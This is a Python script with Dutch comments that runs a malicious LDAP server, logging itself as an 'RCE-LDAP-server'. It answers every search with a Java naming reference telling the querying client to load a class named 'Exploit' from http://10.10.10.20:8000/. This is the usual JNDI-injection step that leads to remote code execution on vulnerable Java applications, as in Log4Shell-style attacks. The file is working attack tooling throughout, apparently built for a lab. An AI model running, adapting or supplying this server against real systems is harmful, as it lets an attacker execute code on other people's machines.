#!/usr/bin/env python3
import datetime
import socket
import sys

HOST = "0.0.0.0"
PORT = 1389
CODEBASE = "http://10.10.10.20:8000/"
CLASS_NAME = "Exploit"


def ts():
    return datetime.datetime.now().strftime("%H:%M:%S")


def ber_len(length: int) -> bytes:
    if length < 0x80:
        return bytes([length])
    raw = length.to_bytes((length.bit_length() + 7) // 8, "big")
    return bytes([0x80 | len(raw)]) + raw


def ber_tlv(tag: int, value: bytes) -> bytes:
    return bytes([tag]) + ber_len(len(value)) + value


def ber_int(val: int) -> bytes:
    if val == 0:
        raw = b"\x00"
    else:
        raw = val.to_bytes((val.bit_length() + 8) // 8, "big")
    return ber_tlv(0x02, raw)


def ber_octet(data: bytes | str) -> bytes:
    if isinstance(data, str):
        data = data.encode("utf-8")
    return ber_tlv(0x04, data)


def ber_enum(val: int) -> bytes:
    return ber_tlv(0x0A, bytes([val]))


def build_bind_response(msg_id: int) -> bytes:
    # BindResponse [APPLICATION 1] (0x61): resultCode=0, matchedDN="", diagnosticMessage=""
    body = ber_enum(0) + ber_octet("") + ber_octet("")
    return ber_tlv(0x30, ber_int(msg_id) + ber_tlv(0x61, body))


def build_search_entry(msg_id: int, dn: str, codebase: str, classname: str) -> bytes:
    # PartialAttribute ::= SEQUENCE { type OCTET STRING, vals SET OF OCTET STRING }
    attr_obj_class = ber_tlv(
        0x30,
        ber_octet("objectClass") + ber_tlv(0x31, ber_octet("javaNamingReference")),
    )
    attr_codebase = ber_tlv(
        0x30,
        ber_octet("javaCodeBase") + ber_tlv(0x31, ber_octet(codebase)),
    )
    attr_classname = ber_tlv(
        0x30,
        ber_octet("javaClassName") + ber_tlv(0x31, ber_octet(classname)),
    )
    attr_factory = ber_tlv(
        0x30,
        ber_octet("javaFactory") + ber_tlv(0x31, ber_octet(classname)),
    )
    attributes = ber_tlv(
        0x30,
        attr_obj_class + attr_codebase + attr_classname + attr_factory,
    )
    entry_body = ber_octet(dn) + attributes
    # SearchResultEntry [APPLICATION 4] (0x64)
    return ber_tlv(0x30, ber_int(msg_id) + ber_tlv(0x64, entry_body))


def build_search_done(msg_id: int) -> bytes:
    # SearchResultDone [APPLICATION 5] (0x65)
    body = ber_enum(0) + ber_octet("") + ber_octet("")
    return ber_tlv(0x30, ber_int(msg_id) + ber_tlv(0x65, body))


def parse_messages(data: bytes):
    """Parseert één of meer LDAPMessages uit de buffer en geeft (msg_id, tag, base_dn) terug."""
    results = []
    i = 0
    while i < len(data):
        if data[i] != 0x30:
            break
        ln_byte = data[i + 1]
        if ln_byte < 0x80:
            ln = ln_byte
            j = i + 2
        else:
            n = ln_byte & 0x7F
            ln = int.from_bytes(data[i + 2 : i + 2 + n], "big")
            j = i + 2 + n
        end = j + ln
        if end > len(data):
            break

        # messageID (INTEGER 0x02)
        if j < end and data[j] == 0x02:
            id_len = data[j + 1]
            msg_id = int.from_bytes(data[j + 2 : j + 2 + id_len], "big")
            op_idx = j + 2 + id_len
            if op_idx < end:
                op_tag = data[op_idx]
                base_dn = ""
                if op_tag == 0x63:  # SearchRequest
                    op_ln_b = data[op_idx + 1]
                    if op_ln_b < 0x80:
                        sr_start = op_idx + 2
                    else:
                        sr_start = op_idx + 2 + (op_ln_b & 0x7F)
                    if sr_start < end and data[sr_start] == 0x04:
                        dn_len = data[sr_start + 1]
                        base_dn = data[sr_start + 2 : sr_start + 2 + dn_len].decode(
                            "utf-8", errors="replace"
                        )
                results.append((msg_id, op_tag, base_dn))
        i = end
    return results


def handle_client(conn, addr):
    print(f"[{ts()}] >>> Verbinding van {addr[0]}:{addr[1]}")
    try:
        conn.settimeout(3)
        while True:
            try:
                chunk = conn.recv(4096)
            except socket.timeout:
                break
            if not chunk:
                break

            msgs = parse_messages(chunk)
            for msg_id, op_tag, base_dn in msgs:
                if op_tag == 0x60:  # BindRequest
                    print(f"[{ts()}]     BindRequest (msg_id={msg_id}) -> stuur BindResponse")
                    conn.sendall(build_bind_response(msg_id))
                elif op_tag == 0x63:  # SearchRequest
                    print(
                        f"[{ts()}]     SearchRequest (msg_id={msg_id}, dn={base_dn!r}) "
                        f"-> stuur Reference ({CODEBASE} | {CLASS_NAME})"
                    )
                    conn.sendall(build_search_entry(msg_id, base_dn, CODEBASE, CLASS_NAME))
                    conn.sendall(build_search_done(msg_id))
    except Exception as exc:
        print(f"[{ts()}]     Fout bij afhandelen verbinding: {exc}")
    finally:
        conn.close()
        print(f"[{ts()}] <<< Verbinding gesloten\n")


def main():
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        sock.bind((HOST, PORT))
    except PermissionError:
        print(f"Geen rechten voor poort {PORT}.")
        sys.exit(1)
    sock.listen(5)
    print(f"[{ts()}] RCE-LDAP-server luistert op {HOST}:{PORT} ...")
    try:
        while True:
            conn, addr = sock.accept()
            handle_client(conn, addr)
    except KeyboardInterrupt:
        print("\nGestopt.")
    finally:
        sock.close()


if __name__ == "__main__":
    main()